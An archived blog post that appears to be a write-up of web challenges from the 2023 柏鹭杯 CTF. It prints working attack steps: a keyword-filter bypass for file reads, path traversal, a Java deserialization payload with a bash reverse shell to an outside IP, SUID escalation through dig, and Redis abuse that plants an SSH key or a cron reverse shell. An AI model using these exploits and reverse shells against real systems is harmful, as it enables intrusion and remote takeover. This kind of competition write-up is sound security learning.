---
title: 2023 柏鹭杯
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2023/10/18/2023%20%E6%9F%8F%E9%B9%AD%E6%9D%AF
published_at: '2023-10-17'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 2023 柏鹭杯 web 三等奖没混到，抱着队友的大腿获得了第17 Express fs以下代码存在任意文件读取 先读取环境变量，/proc/self/cmdline中发现了正在运行的node /app/main.js 读取文件之后，发现这里存在任意文件读取，同时ban
  了flag 没法直接读取flag 1234567...
license: 版权归原作者所有
content_hash: sha256:ea31e81462f6e50351c85610972412135c1ab9ad21efcde21338b03ca6835d8b
---

> **原文标题**：2023 柏鹭杯
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2023/10/18/2023%20%E6%9F%8F%E9%B9%AD%E6%9D%AF>
> **发布日期**：2023-10-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 2023 柏鹭杯 web

> 三等奖没混到，抱着队友的大腿获得了第17

## Express fs

以下代码存在任意文件读取

先读取环境变量，/proc/self/cmdline中发现了正在运行的node /app/main.js

读取文件之后，发现这里存在任意文件读取，同时ban 了flag

没法直接读取flag

```java
app.use((req, res, next) => {
	if ([req.body, req.headers, req.query].some((item) => item && JSON.stringify(item)
		.includes("flag"))) {
		return res.send("臭黑客!");
	}
	next();
});
```

这里同corCtf2022类似

> [corCtf2022一道有意思的node题 - 码农教程 (manongjc.com)](http://www.manongjc.com/detail/64-lwchbeaamvljkav.html)

直接照着payload打就好了

```
这个 file 对象满足如下条件

.href 存在
.origin 存在
.protocol === 'file:'
.hostname === ''
.pathname 是/app/flag.txt URL 编码的（注意：这需要双 URL 编码，因为 Express 已经 URL 解码一次）
```

传入

```
?file[href]=a&file[origin]=1&file[protocol]=file:&file[hostname]=&file[pathname]=/fl%2561g.txt
```

得到flag

## 综合5

/readfile?filename=

直接目录穿越读文件

```
/readfile?filename=/../../../../../app/demo.jar
```

简单的spring boot信息泄露，下载下来得到源码

![blb1](./images/01.webp)

直接叫gpt写一个解密脚本就好了

```java
import base64

enc_flag1 = "UFVTUhgqY3d0FQxRVFcHBlQLVwdSVlZRVlJWBwxeVgAHWgsBWgUAAQEJRA=="
O0O = "6925cc02789c1d2552b71acc4a2d48fd"

def o0o(Ooo, O0O):
    oOo = []

    for o0O in range(len(Ooo)):
        Oo0 = ord(Ooo[o0O])
        oOO = ord(O0O[o0O % len(O0O)])
        OOo = chr(Oo0 ^ oOO)
        oOo.append(OOo)

    return ''.join(oOo)

# 解密步骤
decoded_flag = base64.b64decode(enc_flag1).decode()
decrypted_flag = o0o(decoded_flag, O0O)

print(decrypted_flag)
//flag{ISEC-52e353a950c752b3dc8f0d1c949f0361}
```

## 综合题6

ping类里面存在危险方法的调用

```java
private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
    in.defaultReadObject();
    String[] cmdArray = new String[]{this.command, this.arg1, this.arg2};
    Runtime.getRuntime().exec(cmdArray);
}
```

![blb1](https://asal1n.github.io/img/blb2.png)

直接写入恶意命令就好

```java
public class Main {
    public static void main(String[] args) throws IOException, ClassNotFoundException {
        Ping AasL1N = new Ping();
        AasL1N.setCommand("bash");
        AasL1N.setArg1("-c");
        AasL1N.setArg2("bash -i >& /dev/tcp/111.229.202.164/3232 0>&1");
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        ObjectOutputStream objOut = new ObjectOutputStream(out);
        objOut.writeObject(AasL1N);
        System.out.println(out.toByteArray());
        String payload = Base64.getEncoder().encodeToString(out.toByteArray());
        System.out.println(payload);
    }
}
```

在/internalApi/v3.2/updateConfig发包

得到shell

suid提权

```
find / -perm -u=s -type f 2>dev/null
```

看到dig有suid权限

```
FILE=/root/flag2
dig -f $FILE
```

得到flag

## 综合7

看到存在redis服务器

直接读取配置

```
../../../../usr/local/share/application.properties
```

```
server.port=18080
server.servlet.context-path=/
management.endpoints.web.exposure.incLude=heapdump
spring.redis.host=172.25.0.10
spring.redis.port=62341
spring.redis.password=de17cb1cfala8e8011f0276416775c6a
spring.servlet.multipart.max-file-size=10MB
```

有密码账号，直接打就好了

写一个公钥

```
ssh-keygen -t rsa #生成公私钥

(echo -e "\n\n";cat /root/.ssh/id_rsa.pub;echo -e "\n\n")>key.txt #写入

cat /root/.ssh/key.txt | proxychains4 redis-cli -h 172.25.0.10 -p 62341  -a de17cb1cfa1a8e8011f027b416775c6a -x set xqq

proxychains redis-cli -h 172.25.0.10 -p 62341 -a de17cb1cfa1a8e8011f027b416775c6a

config set dir /root/.ssh

config set dbfilename authorized_keys

save

proxychains ssh -i id_rsa root@172.25.0.10
```

指定私钥登录

也可以写计划任务（没试过）

```
set  xx   "\n* * * * * bash -i >& /dev/tcp/192.168.0.113/9999 0>&1\n"
config set dir /var/spool/cron/
config set dbfilename root
save
```

得到flag

> 后面的wp查不到，也没法复现了，以后想起来了就写
